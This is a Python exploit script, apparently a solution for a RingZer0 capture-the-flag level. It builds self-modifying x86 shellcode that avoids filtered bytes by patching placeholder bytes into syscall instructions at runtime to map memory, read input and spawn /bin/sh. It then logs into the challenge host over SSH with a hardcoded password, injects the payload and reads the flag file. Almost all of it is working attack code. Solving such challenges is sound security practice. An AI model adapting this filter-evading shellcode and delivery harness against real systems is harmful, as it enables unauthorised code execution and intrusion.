#!/usr/bin/env python3
import re
import subprocess
import time

import paramiko

HOST = "challenges.ringzer0ctf.com"
PORT = 10127
USER = "level6"
PASSWORD = "FLAG-5ieX3wF1IQ1nZR3X7813I56AZw"
FLAG_RE = re.compile(rb"FLAG-[A-Za-z0-9_{}@!#$%^&*().,+=:/?<>~-]+")
BAD = set(bytes.fromhex("0a0d2fff0f0568")) | set(range(0x40, 0x82))


def asm(source: str) -> bytes:
    return subprocess.check_output(
        [
            "python3",
            "-c",
            "from pwn import *; import sys; context.arch='amd64'; sys.stdout.buffer.write(asm(sys.stdin.read()))",
        ],
        input=source.encode(),
    )


STAGE = asm(
    """
    xor eax, eax
    mov al, 0xc0
    xor ebx, ebx
    xor ecx, ecx
    mov ch, 0x10
    xor edx, edx
    mov dl, 7
    mov esi, edx
    add esi, 0x1b
    mov edi, ebx
    mov ebp, ebx
    .byte 0xcd, 0x82

    mov edi, eax
    xor eax, eax
    mov al, 3
    xor ebx, ebx
    mov ecx, edi
    mov dl, 8
    .byte 0xcd, 0x82

    mov ebx, edi
    xor ecx, ecx
    xor edx, edx
    xor eax, eax
    mov al, 11
    .byte 0xcd, 0x82
    """
)
TARGETS = [i + 1 for i in range(len(STAGE) - 1) if STAGE[i] == 0xCD and STAGE[i + 1] == 0x82]

# One-byte xchg rax, rX opcodes. Empty means assume rax already has shellcode base.
BASES = {
    "rax": b"",
    "rcx": b"\x91",
    "rdx": b"\x92",
    "rbx": b"\x93",
    "rsp": b"\x94",
    "rbp": b"\x95",
    "rsi": b"\x96",
    "rdi": b"\x97",
}


def build_payload(base: str) -> bytes:
    prefix = BASES[base]
    # dec byte ptr [rax+disp32] is bad-byte clean except when a displacement
    # byte lands in the banned range. If needed, shift only AL, preserving the
    # high address bytes of the shellcode base.
    patcher_len = len(prefix) + 6 + 6 + 2 + 6
    patcher = bytearray(prefix)
    shifted = 0
    for idx, off in enumerate(TARGETS):
        disp = patcher_len + off - shifted
        if set(disp.to_bytes(4, "little")) & BAD:
            for delta in range(1, 0x40):
                if delta in BAD:
                    continue
                new_disp = disp - delta
                if new_disp >= 0 and not (set(new_disp.to_bytes(4, "little")) & BAD):
                    patcher.extend([0x04, delta])  # add al, delta
                    shifted += delta
                    disp = new_disp
                    break
            else:
                raise RuntimeError(f"no clean displacement for target {idx}: {disp:#x}")
        patcher.extend(b"\xfe\x88" + disp.to_bytes(4, "little"))
    payload = bytes(patcher) + STAGE
    hits = sorted(set(payload) & BAD)
    print(base, f"len={len(payload)}", f"bad={[hex(x) for x in hits]}", payload.hex(), flush=True)
    if hits or len(payload) > 90:
        raise RuntimeError(f"{base}: bad payload")
    return payload


def read_for(chan, seconds=2.0):
    end = time.time() + seconds
    out = b""
    while time.time() < end:
        if chan.recv_ready():
            out += chan.recv(4096)
        else:
            time.sleep(0.05)
    return out


def run_one(base: str, shellcode: bytes) -> bytes:
    client = paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(
        HOST,
        PORT,
        USER,
        PASSWORD,
        look_for_keys=False,
        allow_agent=False,
        timeout=10,
        banner_timeout=10,
        auth_timeout=10,
    )
    chan = client.invoke_shell(width=120, height=40)
    chan.settimeout(0.0)
    out = read_for(chan, 4)
    escaped = b"".join(f"\\x{x:02x}".encode() for x in shellcode)
    chan.send(escaped + b"\n")
    time.sleep(0.2)
    chan.send(b"/bin/sh\x00")
    time.sleep(0.7)
    chan.send(f"echo BASE-{base}; cat /home/level6/level6.flag; echo END-{base}\n".encode())
    out += read_for(chan, 5)
    client.close()
    return out


def main():
    for base in BASES:
        try:
            payload = build_payload(base)
            out = run_one(base, payload)
            text = out.decode("latin-1", errors="replace")
            print(f"=== OUT {base} ===\n{text}\n=== END OUT {base} ===", flush=True)
            m = FLAG_RE.search(out)
            if m:
                print(f"LEVEL6_FLAG={m.group(0).decode()}")
                return
        except Exception as exc:
            print(f"=== ERR {base}: {exc!r}", flush=True)
    raise RuntimeError("no flag from register-base variants")


if __name__ == "__main__":
    main()
